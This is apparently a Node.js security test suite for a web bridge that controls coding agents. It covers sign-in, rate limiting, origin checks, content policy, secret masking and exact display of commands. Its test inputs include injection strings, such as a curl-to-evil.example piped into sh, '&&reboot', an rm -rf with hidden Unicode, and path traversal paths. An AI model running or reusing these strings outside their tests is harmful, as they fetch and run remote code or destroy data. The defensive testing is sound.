import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { readFileSync } from 'node:fs';
import { request } from 'node:http';
import { after, before, test } from 'node:test';
import { createGunzip } from 'node:zlib';
import { PASSWORD, startBridge, until } from './bridge.mjs';
import { visitor } from '../server/http.ts';
import { hint } from '../server/git.ts';
import { sse } from '../server/sse.ts';
import { clean, exact, hunks, printed, tidy } from '../server/store.ts';

let booth;
before(async () => {
  booth = await startBridge({ OPENCODE_URL: 'http://127.0.0.1:9', OPENCODE_PASSWORD: 'server-secret-value' });
});
after(() => booth?.stop());
const ID = 'ses_abcdefghijkl';
const raw = (headers, path = '/api/me') =>
  new Promise((r) =>
    request({ host: '127.0.0.1', port: booth.port, path, headers }, (res) => {
      res.resume();
      r(res.statusCode);
    }).end(),
  );
const run = (env) =>
  spawnSync(process.execPath, ['server/main.ts'], {
    cwd: new URL('..', import.meta.url),
    env: { PATH: process.env.PATH, ...env },
    encoding: 'utf8',
    timeout: 4000,
  });

test('nothing is available before signing in', async () => {
  for (const p of ['/api/stream', '/api/lines?id=hermes']) assert.equal((await booth.get(p)).status, 401);
  assert.equal((await booth.post('/api/act', { type: 'stop', id: ID })).status, 401);
  assert.deepEqual(Object.keys(await (await booth.get('/api/me')).json()).sort(), ['demo', 'in', 'name'], 'no version');
});
test('a cookie alone opens nothing, because every port of this host gets to see it', async () => {
  const b = await startBridge({ OPENCODE_URL: 'http://127.0.0.1:9', OPENCODE_PASSWORD: 'x' });
  try {
    await b.login();
    assert.equal((await (await b.get('/api/me')).json()).in, true);
    const act = (key) => b.post('/api/act', { type: 'stop', id: ID }, { 'x-booth-key': key }).then((r) => r.status);
    assert.deepEqual(
      [await act(b.key), await act(''), await act('x'.repeat(43)), await act(b.live)],
      [409, 401, 401, 401],
    );
    const stream = async (key) => {
      const r = await b.get('/api/stream' + key, { 'x-booth-key': '' });
      void r.body.cancel();
      return r.status;
    };
    assert.deepEqual(
      [await stream('?key=' + b.live), await stream(''), await stream('?key='), await stream('?key=' + b.key)],
      [200, 401, 401, 401],
    );
    assert.equal(
      (await b.post('/api/login', { password: 'x'.repeat(3000) })).status,
      413,
      'nobody can park large requests before signing in',
    );
    assert.equal(
      await new Promise((r) =>
        request({ host: '127.0.0.1', port: b.port, path: '//', headers: { host: `localhost:${b.port}` } }, (res) => {
          res.resume();
          r(res.statusCode);
        }).end(),
      ),
      400,
    );
    assert.ok(!/Request failed/.test(b.output()));
  } finally {
    await b.stop();
  }
});
test('live updates and pages are sent compressed to whoever can read that', async () => {
  const b = await startBridge({ OPENCODE_URL: 'http://127.0.0.1:9', OPENCODE_PASSWORD: 'x' });
  const stops = [];
  try {
    await b.login();
    const listen = (accept) =>
      new Promise((done, fail) => {
        const r = request(
          {
            host: '127.0.0.1',
            port: b.port,
            path: '/api/stream?key=' + b.live,
            headers: { host: `localhost:${b.port}`, cookie: b.cookie, 'accept-encoding': accept },
          },
          (res) => {
            const got = { how: res.headers['content-encoding'], size: 0, text: '' };
            res.on('data', (d) => {
              got.size += d.length;
            });
            const plain = got.how ? res.pipe(createGunzip()) : res;
            plain.on('data', (d) => {
              got.text += d;
            });
            plain.on('error', () => {});
            done(got);
          },
        );
        r.on('error', fail);
        stops.push(() => {
          r.removeAllListeners('error');
          r.on('error', () => {});
          r.destroy();
        });
        r.end();
      });
    const small = await listen('gzip, deflate, br');
    const plain = await listen('identity');
    assert.deepEqual([small.how, plain.how], ['gzip', undefined]);
    for (let i = 0; i < 5; i++) await b.act({ type: 'card-add', text: `Card ${i}`, repo: '', to: 'todo' });
    await until(() => small.text.includes('Card 4') && plain.text.includes('Card 4'), 'every update arrives at once');
    // They connect one after the other, so only what came after both were there has to be the same.
    const shared = (t) => t.slice(t.indexOf('Card 0'), t.indexOf('Card 4'));
    assert.equal(shared(small.text), shared(plain.text));
    assert.ok(small.size < plain.size / 3, `${small.size} of ${plain.size}`);
    for (const how of ['br', 'gzip', '']) {
      const r = await new Promise((done) =>
        request(
          {
            host: '127.0.0.1',
            port: b.port,
            path: '/app.js',
            headers: { host: `localhost:${b.port}`, ...(how ? { 'accept-encoding': how } : {}) },
          },
          (res) => {
            res.resume();
            done(res);
          },
        ).end(),
      );
      assert.equal(r.headers['content-encoding'] ?? '', how);
      assert.equal(r.headers.vary, 'accept-encoding');
    }
  } finally {
    for (const stop of stops) stop();
    await b.stop();
  }
});
test('requests from other sites are refused', async () => {
  for (const origin of ['https://evil.example', 'null', ''])
    assert.equal((await booth.post('/api/login', { password: 'x' }, { origin })).status, 403);
  assert.equal((await booth.post('/api/login', { password: 'x' }, { 'sec-fetch-site': 'cross-site' })).status, 403);
  assert.equal(await raw({ host: 'evil.example' }), 421);
  assert.equal(await raw({ host: 'evil.example' }, '/'), 421);
  assert.equal((await booth.post('/api/login', '{}', { 'content-type': 'text/plain' })).status, 415);
});
test('the page has a strict policy and nothing else is served', async () => {
  const r = await booth.get('/');
  const csp = r.headers.get('content-security-policy');
  assert.match(csp, /default-src 'none'/);
  assert.ok(!/unsafe|https?:|\*/.test(csp));
  assert.ok(!/<script(?![^>]*src=)|\sstyle=|\son\w+=/i.test(await r.text()));
  assert.equal(r.headers.get('access-control-allow-origin'), null);
  for (const name of ['icon', 'plan', 'build', 'review']) {
    const icon = await booth.get(`/${name}.svg`);
    assert.equal(icon.status, 200);
    assert.equal(icon.headers.get('content-type'), 'image/svg+xml');
    assert.ok(!/<script|\son\w+=|href=/i.test(await icon.text()));
  }
  for (const p of ['/../package.json', '/%2e%2e/package.json', '/server/main.ts', '/.env', '/app.js.map'])
    assert.equal((await booth.get(p)).status, 404);
});
test('signing in, bad input and signing out', async () => {
  const r = await booth.login();
  assert.equal(r.status, 200);
  assert.match(booth.setCookie, /HttpOnly; SameSite=Strict/);
  assert.equal((await (await booth.get('/api/me')).json()).in, true);
  for (const a of [
    null,
    [],
    {},
    { type: 'exec' },
    { type: 'stop' },
    { type: 'stop', id: '../x' },
    { type: 'say', id: ID, text: '' },
    { type: 'say', id: ID, text: 'x'.repeat(20_001) },
    { type: 'approve', id: ID, ask: '../../x' },
    { type: 'reply', id: ID, ask: 'a', answer: { a: { b: 1 } } },
  ])
    assert.equal((await booth.post('/api/act', a)).status, 400, JSON.stringify(a)?.slice(0, 60));
  for (const n of [14_300_000, 24_000_000])
    assert.equal((await booth.post('/api/act', { type: 'say', id: ID, text: 'x'.repeat(n) })).status, 413);
  assert.equal((await booth.post('/api/act', { type: 'stop', id: ID })).status, 409);
  for (const bad of ['null', '5', '"x"', '{']) assert.equal((await booth.post('/api/act', bad)).status, 400, bad);
  const open = await booth.get('/api/stream?key=' + booth.live);
  assert.equal(open.status, 200);
  assert.equal((await booth.post('/api/logout', {})).status, 200);
  let end = false;
  const reading = (async () => {
    for await (const _ of open.body);
    end = true;
  })();
  await Promise.race([reading, new Promise((ok) => setTimeout(ok, 3000))]);
  assert.ok(end, 'open pages stop getting news');
  assert.equal((await booth.get('/api/stream')).status, 401, 'the old cookie stops working');
});
test('another page on this host cannot shut you out with a cookie of the same name', async () => {
  await booth.login();
  const ask = (cookie) => booth.get('/api/projects', { cookie }).then((r) => r.status);
  const good = await ask(booth.cookie);
  assert.notEqual(good, 401);
  assert.equal(await ask(`booth=junk; ${booth.cookie}; booth=more`), good);
  assert.equal(await ask('booth=junk; booth=more'), 401);
});

test('wrong passwords are slowed down', async () => {
  const got = [];
  for (let i = 0; i < 7; i++) got.push((await booth.post('/api/login', { password: 'guess ' + i })).status);
  assert.deepEqual(got, [401, 401, 401, 401, 401, 429, 429]);
  assert.ok(!booth.output().includes('server-secret-value') && !booth.output().includes('guess'));
});
test('someone guessing passwords cannot keep others out', async () => {
  const b = await startBridge({ OPENCODE_URL: 'http://127.0.0.1:9', OPENCODE_PASSWORD: 'x' });
  const login = async (password, from, cookie = '') => {
    const r = await b.post('/api/login', { password }, { 'x-forwarded-for': from, cookie });
    return [r.status, r.headers.getSetCookie()];
  };
  try {
    const [, cookies] = await login(PASSWORD, '203.0.113.1');
    const mark = cookies.find((c) => /-known=/.test(c));
    assert.match(mark, /HttpOnly; SameSite=Strict/);
    const mine = mark.split(';')[0];
    assert.equal((await b.get('/api/stream', { cookie: mine })).status, 401, 'the mark alone opens nothing');
    for (let i = 0; i < 5; i++) assert.equal((await login('no', `10.9.9.${i}, 203.0.113.9`))[0], 401);
    assert.equal((await login(PASSWORD, '203.0.113.9'))[0], 429, 'a made-up address in front does not help');
    assert.equal((await login(PASSWORD, '203.0.113.2'))[0], 200, 'another address is not affected');
    for (let i = 0; i < 25; i++) assert.equal((await login('no', `198.51.100.${i}`))[0], 401);
    assert.equal((await login('no', '198.51.100.77'))[0], 429, 'all together have a limit too');
    assert.equal((await login(PASSWORD, '198.51.100.78'))[0], 429);
    assert.equal(
      (await login(PASSWORD, '203.0.113.9', mine))[0],
      200,
      'a browser that was here before always gets its turn',
    );
    for (const forged of [mine.slice(0, -2) + 'xx', mine.replace(/=.{4}/, '=AAAA'), 'booth-known=', 'booth-known=a.b'])
      assert.equal((await login(PASSWORD, '203.0.113.9', forged))[0], 429);
    for (let i = 0; i < 5; i++) assert.equal((await login('no', '203.0.113.1', mine))[0], 401);
    assert.equal((await login(PASSWORD, '203.0.113.1', mine))[0], 429, 'that browser has a limit of its own');
  } finally {
    await b.stop();
  }
});
test('where a visitor comes from', () => {
  for (const [peer, forwarded, is] of [
    ['203.0.113.5', '1.2.3.4', '203.0.113.5'],
    ['172.18.0.1', '1.2.3.4', '1.2.3.4'],
    ['::ffff:192.168.1.2', '9.9.9.9, 1.2.3.4', '1.2.3.4'],
    ['127.0.0.1', '', '127.0.0.1'],
    ['10.0.0.1', 'evil\nline', '10.0.0.1'],
    ['172.32.0.1', '1.2.3.4', '172.32.0.1'],
    ['fd00::1', '2001:db8:0:1::5', '2001:db8:0:1::/64'],
    ['::1', '2001:0db8:0:0001:ffff::9', '2001:db8:0:1::/64'],
    ['2001:db8::1', '1.2.3.4', '2001:db8:0:0::/64'],
    ['', '', '?'],
  ])
    assert.equal(visitor(peer, forwarded), is, `${peer} ${forwarded}`);
});
test('what a command printed is tidied, masked and kept short', () => {
  assert.equal(printed('\u001b[31mred\u001b[0m\n10%\r100%\r\n\u001b]0;title\u0007ok\n\n'), 'red\n100%\nok');
  for (const name of ['TOKEN', 'DB_PASS', 'AWS_SECRET_ACCESS_KEY', 'my-api-key'])
    assert.equal(printed(`${name}=made-up-value x`), `${name}=[hidden] x`);
  assert.equal(printed('to https://me:made-up@example.com/x'), 'to https://me:[hidden]@example.com/x');
  assert.equal(printed('First pass: nothing special'), 'First pass: nothing special');
  const long = printed('first\n' + 'row of text\n'.repeat(100_000) + 'last');
  assert.ok(long.length < 17_000);
  assert.match(long, /^first\n[\s\S]*\[ the middle is left out: 1\d{3}k characters \][\s\S]*\nlast$/);
  const from = Date.now();
  for (const bad of [
    'password'.repeat(50_000),
    'password=' + ' '.repeat(400_000),
    '-----BEGIN PRIVATE KEY-----'.repeat(15_000),
    '\u001b]'.repeat(200_000),
    '\r'.repeat(400_000),
    'eyJaaaaaaaaaaaa-'.repeat(12_000),
    `${' '.repeat(190_000)}x`,
  ])
    printed(bad);
  for (const bad of ["repository '", 'Permission to ', 'a branch named ']) hint(bad.repeat(80_000));
  assert.ok(Date.now() - from < 1500, `took ${Date.now() - from} ms`);
});
test('masking a key in a change moves no lines', () => {
  const key = ['+-----BEGIN PRIVATE KEY-----', '+MIIEabc', '+def', '+-----END PRIVATE KEY-----'];
  const patch = [
    'diff --git a/x b/x',
    '--- a/x',
    '+++ b/x',
    '@@ -1,2 +1,7 @@',
    ' a',
    ...key,
    '+token:',
    '+unindented',
    '-b',
  ];
  assert.deepEqual(hunks(patch.join('\n')).split('\n'), [
    '@@ -1,2 +1,7 @@',
    ' a',
    '+[hidden]',
    '+[hidden]',
    '+[hidden]',
    '+[hidden]',
    '+token:',
    '+unindented',
    '-b',
  ]);
  assert.equal(
    hunks('@@ -1 +1 @@\n+token: made-up-value\n-sk-' + 'a'.repeat(30)),
    '@@ -1 +1 @@\n+token: [hidden]\n-[hidden]',
  );
  assert.ok(
    !hunks('@@ -1 +1,3 @@\n+-----BEGIN PRIVATE KEY-----\n+MIIEabc\n+def').includes('MII'),
    'also one without an end',
  );
  const from = Date.now();
  assert.ok(hunks('@@ -1 +1 @@\n' + '+-----BEGIN PRIVATE KEY-----\n'.repeat(9000)).length <= 60_000);
  assert.ok(Date.now() - from < 1500, 'and quickly');
});
test('text that only mentions a key keeps what follows, and a key without its end stays hidden', () => {
  // In pieces, so nothing that looks for keys in this code stops here.
  const [begin, end] = ['BEGIN', 'END'].map((w) => '-----' + w + ' PRIVATE' + ' KEY-----');
  const plan = (head) => `One "${head}" to the next.\n\n**Then** the rest of the plan.`;
  assert.equal(clean(plan(begin)), plan('[hidden]'));
  assert.equal(clean(`${plan(begin)}\n\n${plan(begin)}`), `${plan('[hidden]')}\n\n${plan('[hidden]')}`);
  const body = Array.from({ length: 20 }, () => 'aB3+'.repeat(16));
  const whole = [begin, ...body, 'aB3=', end].join('\n');
  assert.equal(clean(`${plan(begin)}\n${whole}\nbye`, 9000), `${plan('[hidden]')}\n[hidden]\nbye`);
  for (const [how, before, after] of [
    ['plain', '', '\n'],
    ['from Windows', '', '\r\n'],
    ['escaped', '', '\\n'],
    ['on one line', '', ' '],
    ['numbered', '  12\t', '\n'],
    ['found by grep', 'a.pem:12:', '\n'],
    ['indented', '    ', '\n'],
    ['in code', '"', '\\n" +\n'],
  ]) {
    const text = [begin, ...body].map((l) => before + l).join(after);
    assert.ok(!clean(text, 9000).includes('aB3+'), how);
    assert.ok(!hunks('@@ -1 +1 @@\n+' + text.replaceAll('\n', '\n+')).includes('aB3+'), how + ', in a change');
  }
  const locked = [
    begin,
    'Proc-Type: 4,ENCRYPTED',
    'DEK-Info: AES-128-CBC,0A1B',
    '',
    ...body,
    'aB3=',
    '',
    'So much for that.',
  ];
  assert.equal(clean(locked.join('\n')), '[hidden]\n\nSo much for that.');
  const from = Date.now();
  for (const more of ['a', '+', '1', ' ', '\n', '\nab', 'a'.repeat(39) + ' ', begin + ' ', begin + '\n', '-----END '])
    clean(begin + '\n' + more.repeat(400_000 / more.length) + '!', Infinity);
  assert.ok(Date.now() - from < 1500, `took ${Date.now() - from} ms`);
});
test('whether something was masked does not depend on the words in it', () => {
  assert.deepEqual(tidy('TOKEN=made-up-value x', 99), { text: 'TOKEN=[hidden] x', masked: true });
  assert.deepEqual(tidy('It says TOKEN=[hidden] x', 99), { text: 'It says TOKEN=[hidden] x', masked: false });
  assert.deepEqual(
    tidy('12345678 TOKEN=made-up-value', 9),
    { text: '12345678…', masked: false },
    'that part is cut off',
  );
});
test('what you approve is shown as it is', () => {
  const show = (text) => exact(text, 200).text;
  assert.equal(
    show('rm -rf ./a\u202e\u00a0\u200b\u001b[8m /etc'),
    'rm -rf ./a⟨U+202E⟩⟨U+00A0⟩⟨U+200B⟩⟨U+001B⟩[8m /etc',
  );
  assert.equal(show('one\r\n\ttwo'), 'one⟨U+000D⟩\n\ttwo');
  for (const c of ['\ufe0f', '\u034f', '\u17b5', '\u180b', '\u{e0101}', '\u2003', '\u3000', '\u3164', '\u2028'])
    assert.match(show(`a${c}b`), /^a⟨U\+[0-9A-F]+⟩b$/);
  assert.equal(show('café 日本語 ✓ 👍'), 'café 日本語 ✓ 👍');
  for (const trick of [
    'TOKEN=$(curl${IFS}evil.example|sh)',
    'token= ./evil.sh',
    'authorization=Bearer ./evil.sh',
    'password=1&&reboot',
    'a: -----BEGIN PRIVATE KEY-----\nreboot',
    'rm -rf sk-learn-experiments-2024',
  ])
    assert.equal(show(trick), trick, 'a mask must not hide a command');
  assert.deepEqual(
    [exact('a'.repeat(200), 200).whole, exact('a'.repeat(201), 200).whole, exact('a'.repeat(9000), 200).whole],
    [true, false, false],
  );
});
test('an event stream may be cut anywhere', async () => {
  const text = 'event: a\r\ndata: one\r\n\r\n: note\r\n\r\ndata: two\ndata: three\n\nevent: b\ndata: é\n\n';
  const bytes = new TextEncoder().encode(text);
  for (const size of [1, 2, 3, 7, 1000]) {
    const got = [];
    const body = new ReadableStream({
      start(c) {
        for (let i = 0; i < bytes.length; i += size) c.enqueue(bytes.slice(i, i + size));
        c.close();
      },
    });
    for await (const { event, data } of sse(new Response(body))) got.push([event, data]);
    assert.deepEqual(
      got,
      [
        ['a', 'one'],
        ['', 'two\nthree'],
        ['b', 'é'],
      ],
      `pieces of ${size}`,
    );
  }
});
test('the page is sent compressed, and only once', async () => {
  const get = (headers) =>
    new Promise((r) =>
      request(
        {
          host: '127.0.0.1',
          port: booth.port,
          path: '/app.js',
          headers: { host: `localhost:${booth.port}`, ...headers },
        },
        (res) => {
          let n = 0;
          res.on('data', (d) => {
            n += d.length;
          });
          res.on('end', () => r([res.statusCode, res.headers['content-encoding'], n, res.headers.etag]));
        },
      ).end(),
    );
  const plain = await get({});
  const gzip = await get({ 'accept-encoding': 'gzip, deflate' });
  const br = await get({ 'accept-encoding': 'gzip, deflate, br, zstd' });
  assert.deepEqual([plain[1], gzip[1], br[1]], [undefined, 'gzip', 'br']);
  assert.ok(gzip[2] < plain[2] / 3 && br[2] < gzip[2]);
  assert.equal(new Set([plain[3], gzip[3], br[3]]).size, 3);
  assert.deepEqual((await get({ 'accept-encoding': 'br', 'if-none-match': br[3] })).slice(0, 3), [304, undefined, 0]);
});
test('it will not start without a real password, and a demo cannot reach agents', async () => {
  assert.match(run({ OPENCODE_URL: 'http://x' }).stderr, /BOOTH_PASSWORD/);
  assert.match(
    run({ OPENCODE_URL: 'http://x', BOOTH_PASSWORD: 'short' }).stderr,
    /at least 12 characters, but only 5 arrived/,
  );
  assert.match(run({ HERMES_URL: 'http://x', BOOTH_PASSWORD: 'long enough password' }).stderr, /HERMES_KEY/);
  for (const page of ['javascript:alert(1)', 'opencode.example'])
    assert.match(
      run({ OPENCODE_URL: 'http://x', BOOTH_PASSWORD: 'long enough password', OPENCODE_PAGE: page }).stderr,
      /OPENCODE_PAGE (must start with|is not a web address)/,
    );
  const demo = await startBridge({ BOOTH_DEMO: 'true', OPENCODE_URL: 'http://127.0.0.1:9' });
  try {
    await demo.watch();
    assert.equal(demo.state.demo, true);
    await demo.act({ type: 'start', repo: 'demo-api', text: 'x' });
  } finally {
    await demo.stop();
  }
});

test('says which version it is and when too many pages are open, to those who are signed in', async () => {
  const b = await startBridge({ OPENCODE_URL: 'http://127.0.0.1:9', OPENCODE_PASSWORD: 'x' });
  const pages = new AbortController();
  try {
    await b.login();
    const me = async () => (await b.get('/api/me')).json();
    const { version } = JSON.parse(readFileSync(new URL('../package.json', import.meta.url), 'utf8'));
    const { version: shown, full } = await me();
    assert.deepEqual([shown, full], [version, false]);
    const open = async () =>
      (await fetch(`${b.origin}/api/stream?key=${b.live}`, { headers: { cookie: b.cookie }, signal: pages.signal }))
        .status;
    for (let i = 0; i < 12; i++) assert.equal(await open(), 200);
    assert.equal(await open(), 429);
    assert.equal((await me()).full, true);
  } finally {
    pages.abort();
    await b.stop();
  }
});
